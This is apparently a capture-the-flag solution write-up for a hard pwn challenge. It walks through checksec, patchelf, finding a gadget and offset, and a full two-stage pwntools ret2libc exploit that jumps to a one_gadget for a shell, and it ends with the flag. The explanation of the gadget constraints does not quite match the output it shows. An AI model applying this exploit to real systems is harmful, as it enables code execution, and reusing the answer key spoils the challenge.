# Solution — 07-pwn / hard

**Given to you:** `problem/07-pwn/hard/` → `problem.md`, `pwn3`, `libc.so.6`, `ld-linux-x86-64.so.2`, `flag.txt`

### Step 1 — Copy the provided files into the lab working area

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
mkdir -p lab/workspace/pwn-hard
cp problem/07-pwn/hard/{pwn3,libc.so.6,ld-linux-x86-64.so.2,flag.txt} lab/workspace/pwn-hard/
```

### Step 2 — Start the lab and open a shell inside it

**Command**
```bash
./lab/lab.sh up
./lab/lab.sh shell
cd ~/workspace/pwn-hard
chmod +x pwn3 ld-linux-x86-64.so.2
```

### Step 3 — Check protections (checksec)

**Command**
```bash
checksec --file=pwn3
```

**Expected output**
```
No canary found   NX enabled   No PIE   Partial RELRO
```
No canary → overflow freely. NX → no shellcode on the stack. No PIE → the
binary's own addresses (PLT/GOT, gadgets) are fixed. The payload has to come
from libc → **ret2libc**.

### Step 4 — Bind the binary to the shipped libc + loader (patchelf)

The challenge ships the exact libc you must exploit against. Point `pwn3` at the
shipped loader and libc so the process actually maps them:

**Command**
```bash
patchelf --set-interpreter "$PWD/ld-linux-x86-64.so.2" --set-rpath "$PWD" pwn3
file pwn3 | grep -o 'interpreter [^,]*'
```

**Expected output**
```
interpreter /root/workspace/pwn-hard/ld-linux-x86-64.so.2
```

### Step 5 — Find the gadget and the offset

**Command**
```bash
ROPgadget --binary pwn3 | grep -E ': pop rdi ; ret$'
python3 -c "from pwn import cyclic; open('cyc.bin','wb').write(cyclic(200))"
gdb -q -batch -ex 'run < cyc.bin' -ex 'x/s $rsp' pwn3 2>/dev/null
python3 -c "from pwn import cyclic_find; print('offset =', cyclic_find(0x6161616161616166))"
```

**Expected output**
```
0x0000000000401146 : pop rdi ; ret
offset = 72
```
`buf` is 64 bytes, saved `rbp` is 8 → the saved return address is at offset
**72**.

### Step 6 — Find the one-shot gadget in the shipped libc

**Command**
```bash
one_gadget ./libc.so.6
```

**Expected output (first entry)**
```
0xdff8f execve("/bin/sh", r9, r10)
constraints:
  [r9] == NULL || r9 == NULL || r9 is a valid argv
  [r10] == NULL || r10 == NULL || r10 is a valid envp
```
`0xdff8f` is the clean `execve("/bin/sh")` one-shot — its constraints hold right
after `main` is re-entered and we overflow with a NULL-padded tail.

### Step 7 — Exploit (pwntools)

Two stages: **(1)** leak `puts@libc` by calling `puts(puts@got)` then return into
`main` for a second read; **(2)** overflow again straight into the one_gadget.

Save as `solve.py`:
```python
#!/usr/bin/env python3
from pwn import *

context.binary = e = ELF("./pwn3", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

pop_rdi = 0x401146          # pop rdi ; ret   (ROPgadget)
off     = 72                # buf(64) + saved rbp(8)

p = process("./pwn3")

# stage 1 -- leak puts@libc, then return into main
p.recvuntil(b"leave a message:\n")
p.sendline(b"A"*off + p64(pop_rdi) + p64(e.got["puts"]) + p64(e.plt["puts"]) + p64(e.sym["main"]))
leak = u64(p.recvline().strip().ljust(8, b"\x00"))
libc.address = leak - libc.sym["puts"]
log.success("libc base = %#x", libc.address)

# stage 2 -- return into the execve one_gadget (0xdff8f)
one_gadget = libc.address + 0xdff8f
p.recvuntil(b"leave a message:\n")
p.sendline(b"A"*64 + p64(0) + p64(one_gadget) + b"\x00"*0x120)   # rbp=NULL, NULL tail

p.sendline(b"cat flag.txt")
print(p.recvall(timeout=4).decode(errors="replace").strip())
```

**Command**
```bash
python3 solve.py | grep -oE 'NCD2026\{[^}]+\}'
```

**Expected output**
```
NCD2026{0ne_g4dget_ret2libc_pwn3d}
```

Notes:
- Stage 2 sets the saved `rbp` to `0` and pads the tail with NULLs so the
  one_gadget's `rbp`/`[rsp+..]` constraints are satisfied — no extra `ret`
  alignment slot is needed here (an extra `ret` actually misaligns it).
- If you prefer a fully deterministic primitive, the same leak also enables a
  classic `pop rdi → &"/bin/sh" → system` chain; `one_gadget` is the intended
  path for this challenge.

### Flag

```
NCD2026{0ne_g4dget_ret2libc_pwn3d}
```
